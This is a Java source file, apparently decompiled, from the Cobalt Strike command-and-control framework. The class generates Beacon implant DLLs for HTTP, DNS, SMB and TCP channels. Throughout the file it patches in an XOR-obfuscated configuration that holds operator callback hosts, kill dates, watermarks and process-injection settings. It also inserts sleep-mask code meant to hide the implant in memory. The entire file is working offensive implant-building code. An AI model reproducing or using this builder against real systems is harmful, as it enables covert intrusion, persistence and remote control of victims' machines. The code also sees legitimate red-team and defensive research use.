package beacon;

import aggressor.AggressorClient;
import beacon.setup.BeaconDLL;
import beacon.setup.ProcessInject;
import c2profile.Profile;
import common.*;
import dialog.DialogUtils;
import dns.QuickSecurity;
import pe.MalleablePE;
import pe.OBJExecutable;
import pe.PEParser;
import sleep.runtime.SleepUtils;

import java.io.IOException;
import java.io.InputStream;
import java.util.Arrays;
import java.util.LinkedList;
import java.util.Stack;

public class BeaconPayload extends BeaconConstants {
    public static final int EXIT_FUNC_PROCESS = 0;
    public static final int EXIT_FUNC_THREAD = 1;
    private final int D = 769;
    protected Profile c2profile = null;
    protected MalleablePE pe = null;
    protected byte[] publickey = new byte[0];
    protected ScListener listener = null;
    protected int funk = 0;
    protected String arch = null;
    protected AggressorClient client = null;

    public BeaconPayload(ScListener scListener, AggressorClient aggressorClient, String arch, int funk) {
        this.listener = scListener;
        this.c2profile = scListener.getProfile();
        this.publickey = scListener.getPublicKey();
        this.pe = new MalleablePE(this.c2profile);
        this.funk = funk;
        this.arch = arch;
        this.client = aggressorClient;
    }

    public static byte[] beacon_obfuscate(byte[] bytes) {
        byte[] newBytes = new byte[bytes.length];

        for (int i = 0; i < bytes.length; ++i) {
            newBytes[i] = (byte) (bytes[i] ^ 46);
        }

        return newBytes;
    }

    public static void setupPivotFrames(Profile var0, Settings settings) {
        byte[] var2 = CommonUtils.toBytes(var0.getString(".tcp_frame_header"));
        byte[] var3 = CommonUtils.toBytes(var0.getString(".smb_frame_header"));
        Packer packer = new Packer();
        packer.addShort(var2.length + 4);
        packer.append(var2);
        settings.addData(58, packer.getBytes(), 128);
        packer = new Packer();
        packer.addShort(var3.length + 4);
        packer.append(var3);
        settings.addData(57, packer.getBytes(), 128);
    }

    public static String randua(Profile profile) {
        if (profile.getString(".useragent").equals("<RAND>")) {
            try {
                InputStream inputStream = CommonUtils.resource("resources/ua.txt");
                String userAgent = CommonUtils.pick(CommonUtils.bString(CommonUtils.readAll(inputStream)).split("\n"));
                inputStream.close();
                return userAgent;
            } catch (IOException var3) {
                MudgeSanity.logException("randua", var3, false);
                return "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.0)";
            }
        } else {
            return profile.getString(".useragent");
        }
    }

    public BeaconDLL exportBeaconStageHTTP(int port, String callbackHosts, boolean isDNS, boolean isHTTPS) {
        AssertUtils.TestSetValue(this.arch, "x86, x64");
        String fileName = "";
        if ("x86".equals(this.arch)) {
            fileName = "resources/beacon.dll";
        } else if ("x64".equals(this.arch)) {
            fileName = "resources/beacon.x64.dll";
        }

        DevLog.log(DevLog.STORY.CS0216_TEST, this.getClass(), "exportBeaconStageHTTP", "Using BeaconDLL 001");

        BeaconDLL beaconDLL = new BeaconDLL(fileName);
        beaconDLL.originalDLL = this.exportBeaconStage(port, callbackHosts, isDNS, isHTTPS, fileName);

        // pre- and post-process the DLL
        beaconDLL.peProcessedDLL = this.pe.process(beaconDLL.originalDLL, this.arch);

        if (this.client == null) {
            DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportBeaconStageHTTP", "Using Default Loader: " + beaconDLL.fileName);
        } else {
            beaconDLL.setCustomLoaderSize(this.listener.getCustomLoaderSizeKB(this.client, fileName, this.arch));
            if (beaconDLL.usesCustomLoaderSize()) {
                if ("x86".equals(this.arch)) {
                    beaconDLL.customFileName = "resources/beacon" + beaconDLL.getCustomLoaderExtension() + ".dll";
                } else if ("x64".equals(this.arch)) {
                    beaconDLL.customFileName = "resources/beacon.x64" + beaconDLL.getCustomLoaderExtension() + ".dll";
                }

                DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportBeaconStageHTTP", "Using Custom Ref Loader: " + beaconDLL.customFileName);

                // use original dll as custom loader to pass BEACON_RDLL_GENERATE
                beaconDLL.customDLL = this.exportBeaconStage(port, callbackHosts, isDNS, isHTTPS, beaconDLL.customFileName);
            }
        }

        return beaconDLL;
    }

    public BeaconDLL exportBeaconStageDNS(int var1, String var2, boolean var3, boolean var4) {
        AssertUtils.TestSetValue(this.arch, "x86, x64");
        String fileName = "";
        if ("x86".equals(this.arch)) {
            fileName = "resources/dnsb.dll";
        } else if ("x64".equals(this.arch)) {
            fileName = "resources/dnsb.x64.dll";
        }

        DevLog.log(DevLog.STORY.CS0216_TEST, this.getClass(), "exportBeaconStageDNS", "Using BeaconDLL 002");
        BeaconDLL beaconDLL = new BeaconDLL(fileName);
        beaconDLL.originalDLL = this.exportBeaconStage(var1, var2, var3, var4, fileName);
        beaconDLL.peProcessedDLL = this.pe.process(beaconDLL.originalDLL, this.arch);
        if (this.client == null) {
            DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportBeaconStageDNS", "Using Default Loader: " + beaconDLL.fileName);
        } else {
            beaconDLL.setCustomLoaderSize(this.listener.getCustomLoaderSizeKB(this.client, fileName, this.arch));
            if (beaconDLL.usesCustomLoaderSize()) {
                if ("x86".equals(this.arch)) {
                    beaconDLL.customFileName = "resources/dnsb" + beaconDLL.getCustomLoaderExtension() + ".dll";
                } else if ("x64".equals(this.arch)) {
                    beaconDLL.customFileName = "resources/dnsb.x64" + beaconDLL.getCustomLoaderExtension() + ".dll";
                }

                DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportBeaconStageDNS", "Using Custom Ref Loader: " + beaconDLL.customFileName);
                beaconDLL.customDLL = this.exportBeaconStage(var1, var2, var3, var4, beaconDLL.customFileName);
            }
        }

        return beaconDLL;
    }

    protected void setupKillDate(Settings settings) {
        settings.addShort(55, this.funk);
        if (!this.c2profile.hasString(".killdate")) {
            settings.addInt(40, 0);
        } else {
            String var2 = this.c2profile.getString(".killdate");
            String[] var3 = var2.split("-");
            int var4 = (short) CommonUtils.toNumber(var3[0], 0) * 10000;
            int var5 = (short) CommonUtils.toNumber(var3[1], 0) * 100;
            short var6 = (short) CommonUtils.toNumber(var3[2], 0);
            settings.addInt(40, var4 + var5 + var6);
        }
    }

    protected void setupGargle(Settings settings, String var2) throws IOException {
        if (!this.c2profile.option(".stage.sleep_mask")) {
            settings.addInt(41, 0);
        } else {
            settings.addInt(41, 1);

            PEParser peParser = PEParser.load(SleevedResource.readResource(var2));
            boolean obfuscate = this.c2profile.option(".stage.obfuscate");
            boolean useRWX = this.c2profile.option(".stage.userwx");
            Packer packer = new Packer();
            packer.little();
            if (!obfuscate) {
                packer.addInt(0);
                packer.addInt(4096);
            }

            for (Object o : peParser.SectionsTable()) {
                String section = (String) o;
                if (".text".equals(section)) {
                    if (useRWX) {
                        packer.addInt(peParser.sectionAddress(section));
                        packer.addInt(-1);
                        packer.addInt(-1);
                        packer.addInt(peParser.sectionEnd(section));
                    }
                } else {
                    packer.addInt(peParser.sectionAddress(section));
                    packer.addInt(peParser.sectionEnd(section));
                }
            }

            packer.addInt(0);
            packer.addInt(0);
            settings.addData(42, packer.getBytes(), (int) packer.size());
        }
    }

    protected void setupMaxRetryStrategy(Settings settings, String var2) {
        if (var2.matches("exit-\\d+-\\d+-\\d+[m,h,d]")) {
            String[] var3 = var2.split("-");
            int var4 = CommonUtils.toNumber(var3[1], 0);
            int var5 = CommonUtils.toNumber(var3[2], 0);
            char var6 = var3[3].charAt(var3[3].length() - 1);
            int var7 = CommonUtils.toNumber(var3[3].substring(0, var3[3].length() - 1), 0);
            int var8 = 60;
            if (var6 == 'h') {
                var8 = 3600;
            } else if (var6 == 'd') {
                var8 = 86400;
            }

            if (var4 > 0 && var7 > 0) {
                settings.addInt(71, var4);
                settings.addInt(72, var5);
                settings.addInt(73, var7 * var8);
                return;
            }
        }

        if (!var2.equals("none")) {
            String var9 = "Max retry strategy '" + var2 + "' is not valid, defaulting to none";
            CommonUtils.print_warn(var9);
            DialogUtils.showInfo(var9);
        }

        settings.addInt(71, 0);
        settings.addInt(72, 0);
        settings.addInt(73, 0);
    }

    protected void setupDNS(Settings settings) throws IOException {
        int maxdns = Integer.parseInt(this.c2profile.getString(".dns-beacon.maxdns"));
        if (maxdns < 0 || maxdns > 255) {
            maxdns = 255;
        }

        long var3 = CommonUtils.ipToLong(this.c2profile.getString(".dns-beacon.dns_idle"));
        int var5 = Integer.parseInt(this.c2profile.getString(".dns-beacon.dns_sleep"));
        settings.addShort(6, maxdns);
        settings.addInt(19, (int) var3);
        settings.addInt(20, var5);
        String var6 = this.c2profile.getString(".dns-beacon.beacon");
        String var7 = this.getStringOrDefault(this.c2profile.getString(".dns-beacon.get_A"), "cdn.");
        String var8 = this.getStringOrDefault(this.c2profile.getString(".dns-beacon.get_AAAA"), "www6.");
        String var9 = this.getStringOrDefault(this.c2profile.getString(".dns-beacon.get_TXT"), "api.");
        String var10 = this.getStringOrDefault(this.c2profile.getString(".dns-beacon.put_metadata"), "www.");
        String var11 = this.getStringOrDefault(this.c2profile.getString(".dns-beacon.put_output"), "post.");
        settings.addString(60, var6, 33);
        settings.addString(61, var7, 33);
        settings.addString(62, var8, 33);
        settings.addString(63, var9, 33);
        settings.addString(64, var10, 33);
        settings.addString(65, var11, 33);
        settings.addString(66, this.listener.getDNSResolverString(), 15);
    }

    private String getStringOrDefault(String var1, String var2) {
        return var1 != null && !"".equals(var1) ? var1 : var2;
    }

    protected void setupHTTP(Settings settings) throws IOException {
        String userAgent = randua(this.c2profile);
        String uri = CommonUtils.pick(this.c2profile.getString(".http-post.uri").split(" "));
        byte[] serverOutput = this.c2profile.recover_binary(".http-get.server.output");
        byte[] var5 = this.c2profile.apply_binary(".http-get.client");
        byte[] var6 = this.c2profile.apply_binary(".http-post.client");
        settings.addString(9, userAgent, 256);
        settings.addString(10, uri, 64);
        settings.addData(11, serverOutput, 256);
        settings.addData(12, var5, 512);
        settings.addData(13, var6, 512);
        String headersToRemove = this.c2profile.getHeadersToRemove();
        if (headersToRemove.length() > 0) {
            settings.addString(59, headersToRemove, 64);
        }
    }

    protected byte[] getSleepMaskPlaceholderArray(String type) {
        int length = 769;
        int flag = type.equals("tcp") ? 4 : 8;

        /*
        __debugbreak();
        __nop();
        __nop();
        __nop();
        __nop();
        __nop();
        __nop();
        __nop();

        File Type: COFF OBJECT
        square:
          0000000000000004: CC                 int         3
          0000000000000005: 90                 nop
          0000000000000006: 90                 nop
          0000000000000007: 90                 nop
          0000000000000008: 90                 nop
          0000000000000009: 90                 nop
          000000000000000A: 90                 nop
          000000000000000B: 90                 nop
         */

        byte[] bytes = new byte[length];
        for (int i = 0; i < bytes.length; ++i) {
            bytes[i] = (byte) (i % flag == 0 ? -52 : -112);  // -52 => CC, -112 => 90
        }

        if (this.arch.equals("x64")) {
            bytes[bytes.length - 1] = -61;
        } else {
            bytes[bytes.length - 1] = -61;
        }

        return bytes;
    }

    private byte[] getUserDefinedSleepMask(String type) {
        if (this.client == null) {
            return null;
        } else {
            Stack stack = new Stack();
            stack.push(SleepUtils.getScalar(this.arch));
            stack.push(SleepUtils.getScalar(type));

            String userDefinedSleepMask = this.client.getScriptEngine().format("BEACON_SLEEP_MASK", stack);
            if (userDefinedSleepMask != null) {
                if (userDefinedSleepMask.length() > 0 && userDefinedSleepMask.length() <= 769) {
                    return CommonUtils.toBytes(userDefinedSleepMask);
                }

                CommonUtils.print_warn("The user provided sleep mask for the '" + type + "' type has a size of " + userDefinedSleepMask.length() + " bytes, which exceeds the max size limit. The default sleep mask will be used.");
            }

            return null;
        }
    }

    private byte[] getDefaultSleepMask(String type) {
        String fileName;
        if (type.equals("default")) {
            fileName = "resources/sleepmask." + this.arch + ".o";
        } else {
            fileName = "resources/sleepmask_" + type + "." + this.arch + ".o";
        }

        byte[] bytes = SleevedResource.readResource(fileName);
        OBJExecutable objExecutable = new OBJExecutable(bytes, "_gargle_it");
        objExecutable.parse();
        return objExecutable.getCode();
    }

    private byte[] patchSleepMask(byte[] var1) {
        int var2 = 0;

        for (int i = var1.length - 1; i >= 0 && var1[i] == -112; --i) {
            ++var2;
        }

        if (var2 > 0) {
            var1 = Arrays.copyOf(var1, var1.length - var2);
        }

        return var1;
    }

    protected byte[] patchSleepMask(byte[] originalDll, String type) {
        // default: HTTP, HTTPS and DNS Beacons
        AssertUtils.TestSetValue(type, "default, smb, tcp");
        byte[] sleepMaskPlaceholderArray = this.getSleepMaskPlaceholderArray(type);
        byte[] sleepMaskDll = this.getUserDefinedSleepMask(type);
        if (sleepMaskDll == null) {
            sleepMaskDll = this.getDefaultSleepMask(type);
        }

        sleepMaskDll = this.patchSleepMask(sleepMaskDll);

        byte[] targetArray = new byte[sleepMaskPlaceholderArray.length];
        for (int i = 0; i < sleepMaskPlaceholderArray.length; ++i) {
            targetArray[i] = sleepMaskDll[i % sleepMaskDll.length];
        }

        return CommonUtils.patch(originalDll, sleepMaskPlaceholderArray, targetArray, targetArray.length);
    }

    protected byte[] exportBeaconStage(int port, String callbackHosts, boolean isDNS, boolean isHTTPS, String template) {
        try {
            byte[] dllContents = SleevedResource.readResource(template);
            String[] getUri = this.c2profile.getString(".http-get.uri").split(" ");
            String[] var10 = callbackHosts.split(",\\s*");
            LinkedList var11 = new LinkedList();

            for (String s : var10) {
                var11.add(s);
                var11.add(CommonUtils.pick(getUri));
            }

            String strategy = this.listener.getStrategy();
            int var13 = BeaconConstants.getStrategyID(strategy);
            if (strategy.startsWith("rotate") || strategy.startsWith("failover")) {
                var13 = 2;
            }

            int var14 = -1;
            if (strategy.startsWith("rotate")) {
                var14 = BeaconConstants.parseStrategyForNumber(strategy, "rotate");
            }

            int var15 = -1;
            if (strategy.equals("failover")) {
                var15 = 0;
            } else if (strategy.startsWith("failover") && strategy.endsWith("x")) {
                var15 = BeaconConstants.parseStrategyForNumber(strategy, "failover");
            }

            int var16 = -1;
            if (strategy.startsWith("failover") && (strategy.endsWith("s") || strategy.endsWith("m") || strategy.endsWith("h") || strategy.endsWith("d"))) {
                var16 = BeaconConstants.parseStrategyForNumber(strategy, "failover");
            }

            while (var11.size() > 2 && CommonUtils.join(var11, ",").length() > 255) {
                String var17 = String.valueOf(var11.removeLast());
                String var18 = String.valueOf(var11.removeLast());
                CommonUtils.print_info("dropping " + var18 + var17 + " from Beacon profile for size");
            }

            int var29 = Integer.parseInt(this.c2profile.getString(".sleeptime"));
            int var30 = this.c2profile.size(".http-get.server.output", 1048576);
            int var19 = Integer.parseInt(this.c2profile.getString(".jitter"));
            if (var19 < 0 || var19 > 99) {
                var19 = 0;
            }

            int var20 = 0;
            if (isDNS) {
                var20 |= 1;
            }

            if (isHTTPS) {
                var20 |= 8;
            }

            Settings settings = new Settings();
            settings.addShort(1, var20);
            settings.addShort(2, port);
            settings.addInt(3, var29);
            settings.addInt(4, var30);
            settings.addShort(5, var19);
            settings.addData(7, this.publickey, 256);
            settings.addString(8, CommonUtils.join(var11, ","), 256);
            settings.addShort(67, var13);
            settings.addInt(68, var14);
            settings.addInt(69, var15);
            settings.addInt(70, var16);
            settings.addData(14, CommonUtils.asBinary(this.c2profile.getString(".spawnto")), 16);
            settings.addString(29, this.c2profile.getString(".post-ex.spawnto_x86"), 64);
            settings.addString(30, this.c2profile.getString(".post-ex.spawnto_x64"), 64);
            settings.addShort(31, QuickSecurity.getCryptoScheme());
            settings.addString(26, this.c2profile.getString(".http-get.verb"), 16);
            settings.addString(27, this.c2profile.getString(".http-post.verb"), 16);
            settings.addInt(28, this.c2profile.shouldChunkPosts() ? 96 : 0);
            settings.addInt(37, this.c2profile.getInt(".watermark"));
            settings.addString(36, this.c2profile.getString(".watermarkHash"), 32);
            settings.addShort(38, this.c2profile.option(".stage.cleanup") ? 1 : 0);
            settings.addShort(39, this.c2profile.exerciseCFGCaution() ? 1 : 0);
            this.setupMaxRetryStrategy(settings, this.listener.getMaxRetryStrategy());
            if (isDNS) {
                this.setupDNS(settings);
            } else {
                this.setupHTTP(settings);
            }

            String var22 = this.listener.getHostHeader();
            if (var22 != null && var22.length() != 0) {
                if (Profile.usesHostBeacon(this.c2profile)) {
                    settings.addString(54, "", 128);
                } else {
                    settings.addString(54, "Host: " + this.listener.getHostHeader() + "\r\n", 128);
                }
            } else {
                settings.addString(54, "", 128);
            }

            if (Profile.usesCookieBeacon(this.c2profile)) {
                settings.addShort(50, 1);
            } else {
                settings.addShort(50, 0);
            }

            ProxyServer proxyServer = ProxyServer.parse(this.listener.getProxyString());
            proxyServer.setup(settings);
            setupPivotFrames(this.c2profile, settings);
            this.setupKillDate(settings);
            this.setupGargle(settings, template);
            (new ProcessInject(this.c2profile)).apply(settings);

            byte[] patchedSettings = settings.toPatch();
            patchedSettings = beacon_obfuscate(patchedSettings);

            dllContents = this.patchSleepMask(dllContents, "default");

            String originalDll = CommonUtils.bString(dllContents);

            int settingsIdx = originalDll.indexOf("AAAABBBBCCCCDDDDEEEEFFFF");

            originalDll = CommonUtils.replaceAt(originalDll, CommonUtils.bString(patchedSettings), settingsIdx);

            return CommonUtils.toBytes(originalDll);
        } catch (IOException ioException) {
            MudgeSanity.logException("export Beacon stage: " + template, ioException, false);
            return new byte[0];
        }
    }

    public BeaconDLL exportReverseTCPStage() {
        DevLog.log(DevLog.STORY.CS0216_TEST, this.getClass(), "exportReverseTCPStage", "Using BeaconDLL 005");
        BeaconDLL beaconDLL = new BeaconDLL();
        if (this.arch.equals("x64")) {
            beaconDLL.fileName = "resources/pivot.x64.dll";
        } else {
            beaconDLL.fileName = "resources/pivot.dll";
        }

        beaconDLL.originalDLL = this.exportTCPDLL(beaconDLL.fileName, "reverse");
        beaconDLL.peProcessedDLL = this.pe.process(beaconDLL.originalDLL, this.arch);
        if (this.client == null) {
            DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportReverseTCPStage", "Using Default Loader: " + beaconDLL.fileName);
        } else {
            beaconDLL.setCustomLoaderSize(this.listener.getCustomLoaderSizeKB(this.client, beaconDLL.fileName, this.arch));
            if (beaconDLL.usesCustomLoaderSize()) {
                if ("x86".equals(this.arch)) {
                    beaconDLL.customFileName = "resources/pivot" + beaconDLL.getCustomLoaderExtension() + ".dll";
                } else if ("x64".equals(this.arch)) {
                    beaconDLL.customFileName = "resources/pivot.x64" + beaconDLL.getCustomLoaderExtension() + ".dll";
                }

                DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportReverseTCPStage", "Using Custom Ref Loader: " + beaconDLL.customFileName);
                beaconDLL.customDLL = this.exportTCPDLL(beaconDLL.customFileName, "reverse");
            }
        }

        return beaconDLL;
    }

    public BeaconDLL exportBindTCPStage() {
        DevLog.log(DevLog.STORY.CS0216_TEST, this.getClass(), "exportBindTCPStage", "Using BeaconDLL 006");
        BeaconDLL beaconDLL = new BeaconDLL();
        if (this.arch.equals("x64")) {
            beaconDLL.fileName = "resources/pivot.x64.dll";
        } else {
            beaconDLL.fileName = "resources/pivot.dll";
        }

        beaconDLL.originalDLL = this.exportTCPDLL(beaconDLL.fileName, "bind");
        beaconDLL.peProcessedDLL = this.pe.process(beaconDLL.originalDLL, this.arch);
        if (this.client == null) {
            DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportBindTCPStage", "Using Default Loader: " + beaconDLL.fileName);
        } else {
            beaconDLL.setCustomLoaderSize(this.listener.getCustomLoaderSizeKB(this.client, beaconDLL.fileName, this.arch));
            if (beaconDLL.usesCustomLoaderSize()) {
                if (this.arch.equals("x64")) {
                    beaconDLL.customFileName = "resources/pivot.x64" + beaconDLL.getCustomLoaderExtension() + ".dll";
                } else {
                    beaconDLL.customFileName = "resources/pivot" + beaconDLL.getCustomLoaderExtension() + ".dll";
                }

                DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportBindTCPStage", "Using Custom Ref Loader: " + beaconDLL.customFileName);
                beaconDLL.customDLL = this.exportTCPDLL(beaconDLL.customFileName, "bind");
            }
        }

        return beaconDLL;
    }

    public BeaconDLL exportSMBStage() {
        DevLog.log(DevLog.STORY.CS0216_TEST, this.getClass(), "exportSMBStage", "Using BeaconDLL 003");
        BeaconDLL beaconDLL = new BeaconDLL();
        if (this.arch.equals("x64")) {
            beaconDLL.fileName = "resources/pivot.x64.dll";
        } else {
            beaconDLL.fileName = "resources/pivot.dll";
        }

        beaconDLL.originalDLL = this.exportSMBDLL(beaconDLL.fileName, false);
        beaconDLL.peProcessedDLL = this.pe.process(beaconDLL.originalDLL, this.arch);
        beaconDLL.setCustomLoaderSize(this.listener.getCustomLoaderSizeKB(this.client, beaconDLL.fileName, this.arch));
        if (this.client == null) {
            DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportSMBStage", "Using Default Loader: " + beaconDLL.fileName);
        } else if (beaconDLL.usesCustomLoaderSize()) {
            if (this.arch.equals("x64")) {
                beaconDLL.customFileName = "resources/pivot.x64" + beaconDLL.getCustomLoaderExtension() + ".dll";
            } else {
                beaconDLL.customFileName = "resources/pivot" + beaconDLL.getCustomLoaderExtension() + ".dll";
            }

            DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportSMBStage", "Using Custom Ref Loader: " + beaconDLL.customFileName);
            beaconDLL.customDLL = this.exportSMBDLL(beaconDLL.customFileName, false);
        }

        return beaconDLL;
    }

    public BeaconDLL exportExternalC2Stage() {
        DevLog.log(DevLog.STORY.CS0216_TEST, this.getClass(), "exportExternalC2Stage", "Using BeaconDLL 004");
        BeaconDLL beaconDLL = new BeaconDLL();
        if (this.arch.equals("x64")) {
            beaconDLL.fileName = "resources/extc2.x64.dll";
        } else {
            beaconDLL.fileName = "resources/extc2.dll";
        }

        beaconDLL.originalDLL = this.exportSMBDLL(beaconDLL.fileName, true);
        beaconDLL.peProcessedDLL = this.pe.process(beaconDLL.originalDLL, this.arch);
        if (this.client == null) {
            DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportExternalC2Stage", "Using Default Loader: " + beaconDLL.fileName);
        } else {
            beaconDLL.setCustomLoaderSize(this.listener.getCustomLoaderSizeKB(this.client, beaconDLL.fileName, this.arch));
            if (beaconDLL.usesCustomLoaderSize()) {
                if (this.arch.equals("x64")) {
                    beaconDLL.customFileName = "resources/extc2.x64" + beaconDLL.getCustomLoaderExtension() + ".dll";
                } else {
                    beaconDLL.customFileName = "resources/extc2" + beaconDLL.getCustomLoaderExtension() + ".dll";
                }

                DevLog.log(DevLog.STORY.CS0541, this.getClass(), "exportExternalC2Stage", "Using Custom Ref Loader: " + beaconDLL.customFileName);
                beaconDLL.customDLL = this.exportSMBDLL(beaconDLL.customFileName, true);
            }
        }

        return beaconDLL;
    }

    public byte[] exportSMBDLL(String var1, boolean var2) {
        try {
            long var3 = System.currentTimeMillis();
            byte[] var5 = SleevedResource.readResource(var1);
            String var6 = this.listener.getPipeName(".");
            Settings settings = new Settings();
            settings.addShort(1, 2);
            settings.addShort(2, 4444);
            settings.addInt(3, 10000);
            settings.addInt(4, 1048576);
            settings.addShort(5, 0);
            settings.addShort(6, 0);
            settings.addData(7, this.publickey, 256);
            settings.addString(8, "", 256);
            settings.addString(9, "", 128);
            settings.addString(10, "", 64);
            settings.addString(11, "", 256);
            settings.addString(12, "", 256);
            settings.addString(13, "", 256);
            settings.addData(14, CommonUtils.asBinary(this.c2profile.getString(".spawnto")), 16);
            settings.addString(29, this.c2profile.getString(".post-ex.spawnto_x86"), 64);
            settings.addString(30, this.c2profile.getString(".post-ex.spawnto_x64"), 64);
            settings.addString(15, var6, 128);
            settings.addShort(31, QuickSecurity.getCryptoScheme());
            this.setupKillDate(settings);
            settings.addInt(37, this.c2profile.getInt(".watermark"));
            settings.addString(36, this.c2profile.getString(".watermarkHash"), 32);
            settings.addShort(38, this.c2profile.option(".stage.cleanup") ? 1 : 0);
            settings.addShort(39, this.c2profile.exerciseCFGCaution() ? 1 : 0);
            this.setupGargle(settings, var1);
            setupPivotFrames(this.c2profile, settings);
            (new ProcessInject(this.c2profile)).apply(settings);
            byte[] var8 = settings.toPatch();
            var8 = beacon_obfuscate(var8);
            if (!var2) {
                var5 = this.patchSleepMask(var5, "tcp");
            }

            var5 = this.patchSleepMask(var5, "smb");
            String var9 = CommonUtils.bString(var5);
            int var10 = var9.indexOf("AAAABBBBCCCCDDDDEEEEFFFF");
            var9 = CommonUtils.replaceAt(var9, CommonUtils.bString(var8), var10);
            return CommonUtils.toBytes(var9);
        } catch (IOException var11) {
            MudgeSanity.logException("export SMB DLL", var11, false);
            return new byte[0];
        }
    }

    public byte[] exportTCPDLL(String var1, String var2) {
        AssertUtils.TestSetValue(var2, "bind, reverse");

        try {
            long var3 = System.currentTimeMillis();
            byte[] var5 = SleevedResource.readResource(var1);
            Settings settings = new Settings();
            if ("bind".equals(var2)) {
                settings.addShort(1, 16);
            } else {
                settings.addShort(1, 4);
            }

            settings.addShort(2, this.listener.getPort());
            settings.addInt(3, 10000);
            settings.addInt(4, 1048576);
            settings.addShort(5, 0);
            settings.addShort(6, 0);
            settings.addData(7, this.publickey, 256);
            if ("bind".equals(var2)) {
                if (this.listener.isLocalHostOnly()) {
                    settings.addInt(49, (int) CommonUtils.ipToLong("127.0.0.1"));
                } else {
                    settings.addInt(49, (int) CommonUtils.ipToLong("0.0.0.0"));
                }
            } else {
                settings.addString(8, this.listener.getStagerHost(), 256);
            }

            settings.addString(9, "", 128);
            settings.addString(10, "", 64);
            settings.addString(11, "", 256);
            settings.addString(12, "", 256);
            settings.addString(13, "", 256);
            settings.addData(14, CommonUtils.asBinary(this.c2profile.getString(".spawnto")), 16);
            settings.addString(29, this.c2profile.getString(".post-ex.spawnto_x86"), 64);
            settings.addString(30, this.c2profile.getString(".post-ex.spawnto_x64"), 64);
            settings.addString(15, "", 128);
            settings.addShort(31, QuickSecurity.getCryptoScheme());
            this.setupKillDate(settings);
            settings.addInt(37, this.c2profile.getInt(".watermark"));
            settings.addString(36, this.c2profile.getString(".watermarkHash"), 32);
            settings.addShort(38, this.c2profile.option(".stage.cleanup") ? 1 : 0);
            settings.addShort(39, this.c2profile.exerciseCFGCaution() ? 1 : 0);
            this.setupGargle(settings, var1);
            setupPivotFrames(this.c2profile, settings);
            (new ProcessInject(this.c2profile)).apply(settings);
            byte[] var7 = settings.toPatch();
            var7 = beacon_obfuscate(var7);
            var5 = this.patchSleepMask(var5, "tcp");
            var5 = this.patchSleepMask(var5, "smb");
            String var8 = CommonUtils.bString(var5);
            int var9 = var8.indexOf("AAAABBBBCCCCDDDDEEEEFFFF");
            var8 = CommonUtils.replaceAt(var8, CommonUtils.bString(var7), var9);
            return CommonUtils.toBytes(var8);
        } catch (IOException var10) {
            MudgeSanity.logException("export TCP DLL", var10, false);
            return new byte[0];
        }
    }
}
